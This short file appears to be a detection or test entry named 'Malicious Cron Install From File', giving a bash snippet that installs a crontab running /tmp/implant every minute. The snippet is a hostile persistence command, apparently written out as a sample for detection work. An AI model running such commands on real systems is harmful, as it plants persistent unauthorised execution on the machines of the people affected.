---
name: Malicious Cron Install From File
---
```bash
printf '* * * * * /tmp/implant\n' > /tmp/jobs
crontab /tmp/jobs
```
